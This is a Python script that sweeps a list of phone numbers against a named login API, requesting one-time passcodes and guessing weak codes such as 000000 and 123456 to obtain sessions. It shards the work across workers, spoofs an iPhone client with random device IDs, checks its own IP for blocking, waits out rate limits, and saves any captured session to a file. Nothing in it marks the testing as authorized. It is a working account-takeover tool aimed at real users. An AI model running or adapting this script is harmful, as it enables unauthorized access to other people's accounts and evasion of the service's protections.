#!/usr/bin/env python3
"""R6 GH-relay OTP sweep (v2: path via env OTP_REQ_PATH / OTP_VER_PATH for matrix bypass)."""
import json, sys, time, uuid, urllib.request, urllib.error, os

BASE = "https://api.2bb2.io"
UA = "Mozilla/5.0 (iPhone; CPU iPhone OS 17_5 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Mobile/15E148"
CODES = ["000000", "123456", "111111"]
APP = os.environ.get("OTP_APP") or os.environ.get("APP_ID", "io.bb2.client")
PLAT = os.environ.get("OTP_PLAT") or os.environ.get("PLATFORM", "ios")
BASE = os.environ.get("OTP_BASE", "https://api.2bb2.io")
PHONES_FILE = os.environ.get("PHONES_FILE", "phones.txt")
REQ_PATH = os.environ.get("OTP_REQ_PATH", "/api/v2/auth/otp/request")
VER_PATH = os.environ.get("OTP_VER_PATH", "/api/v2/auth/otp/verify")
SHARD = int(sys.argv[1]) if len(sys.argv) > 1 else 0
NSHARDS = int(sys.argv[2]) if len(sys.argv) > 2 else 1
SLEEP = float(sys.argv[3]) if len(sys.argv) > 3 else 1.2
OUT = "out/shard-%d.jsonl" % SHARD

def call(method, path, body=None, timeout=25):
    h = {"X-App-Id": APP, "X-Country-Code": "LB", "X-Device-Id": str(uuid.uuid4()),
         "Client-Platform": PLAT, "X-App-Version": "3.2.1", "Accept": "application/json",
         "User-Agent": UA, "Accept-Language": "en-LB,en;q=0.9"}
    data = None
    if body is not None:
        data = json.dumps(body).encode(); h["Content-Type"] = "application/json"
    req = urllib.request.Request(BASE + path, data=data, headers=h, method=method)
    t0 = time.time()
    try:
        with urllib.request.urlopen(req, timeout=timeout) as r:
            code = r.status; raw = r.read(8000).decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        code = e.code; raw = e.read(8000).decode("utf-8", "replace")
    except Exception as e:
        code = 0; raw = str(e)[:300]
    return code, raw, round(time.time() - t0, 2)

def variants(p):
    cc = "+966" if p.startswith("+966") else "+961"
    d = p[4:] if p.startswith(("+961", "+966")) else p
    v = [cc + " " + d[:2] + " " + d[2:], cc + " " + d[:3] + " " + d[3:],
         cc + " " + d[0] + " " + d[1:3] + " " + d[3:5] + " " + d[5:],
         cc + " " + d[:1] + " " + d[1:]]
    out = []
    for x in v:
        if x not in out: out.append(x)
    return out

def log(rec):
    os.makedirs("out", exist_ok=True)
    with open(OUT, "a") as f:
        f.write(json.dumps(rec, ensure_ascii=False) + "\n")
        f.flush()

def retry_after(raw):
    try:
        d = json.loads(raw)
        for e in d.get("errors", []):
            ra = (e.get("extensions") or {}).get("retry_after_seconds")
            if ra: return int(ra)
    except Exception:
        pass
    return None

def main():
    code, raw, dt = call("GET", "/api/v2/cms/countries")
    ip = ""
    try:
        ip = urllib.request.urlopen("https://api.ipify.org", timeout=10).read().decode()
    except Exception: pass
    log({"shard": SHARD, "step": "probe", "ip": ip, "status": code, "resp": raw[:300], "dt": dt})
    print("PROBE shard", SHARD, "ip", ip, "status", code, "req_path", REQ_PATH, "ver_path", VER_PATH, flush=True)
    if code != 200:
        print("IP_BLOCKED", SHARD, flush=True); return
    phones = [l.strip() for l in open(PHONES_FILE) if l.strip() and not l.startswith("#")]
    mine = [p for i, p in enumerate(phones) if i % NSHARDS == SHARD]
    print("shard", SHARD, "phones", len(mine), flush=True)
    for p in mine:
        val = None; vid = None
        for i, v in enumerate(variants(p)):
            code, raw, dt = call("POST", REQ_PATH, {"data": {"channel": "PHONE", "value": v, "purpose": "LOGIN"}})
            log({"phone": p, "step": "req", "v": i, "value": v, "status": code, "resp": raw[:3000], "dt": dt, "path": REQ_PATH})
            print("REQ", p, i, v, code, raw[:100].replace("\n", " "), flush=True)
            time.sleep(SLEEP)
            if code == 200:
                val = v
                try: vid = json.loads(raw)["data"]["verification_id"]
                except Exception: vid = None
                break
            if code == 429:
                ra = retry_after(raw)
                if ra and ra <= 150:
                    time.sleep(ra + 3)
                    code, raw, dt = call("POST", REQ_PATH, {"data": {"channel": "PHONE", "value": v, "purpose": "LOGIN"}})
                    log({"phone": p, "step": "req_after429", "v": i, "value": v, "status": code, "resp": raw[:3000], "dt": dt, "path": REQ_PATH})
                    print("REQ429-retry", p, code, raw[:80].replace("\n", " "), flush=True)
                    time.sleep(SLEEP)
                    if code == 200:
                        val = v
                        try: vid = json.loads(raw)["data"]["verification_id"]
                        except Exception: vid = None
                break
            if "LOGIN_PAUSED" in raw:
                continue
            break
        if not vid:
            print("NOVID", p, flush=True)
            continue
        for c in CODES:
            code, raw, dt = call("POST", VER_PATH, {"data": {"verification_id": vid, "code": c}})
            log({"phone": p, "step": "ver", "value": val, "vid": vid, "code": c, "status": code, "resp": raw[:3000], "dt": dt, "path": VER_PATH})
            print("VER", p, c, code, raw[:110].replace("\n", " "), flush=True)
            time.sleep(SLEEP)
            if code == 200:
                print("*** SESSION", p, c, raw[:600], flush=True)
                open("out/SESSION.txt", "w").write(json.dumps({"phone": p, "code": c, "vid": vid, "resp": raw}, ensure_ascii=False))
                print("SHARD_DONE", SHARD, flush=True)
                return
            if code == 401:
                print("*** ORACLE401", p, c, raw[:300], flush=True)
                break
            if code == 429:
                break
            if code == 400 and ("OTP_MISMATCH" not in raw and "OTP_EXHAUSTED" not in raw):
                break
    print("SHARD_DONE", SHARD, flush=True)

if __name__ == "__main__":
    main()
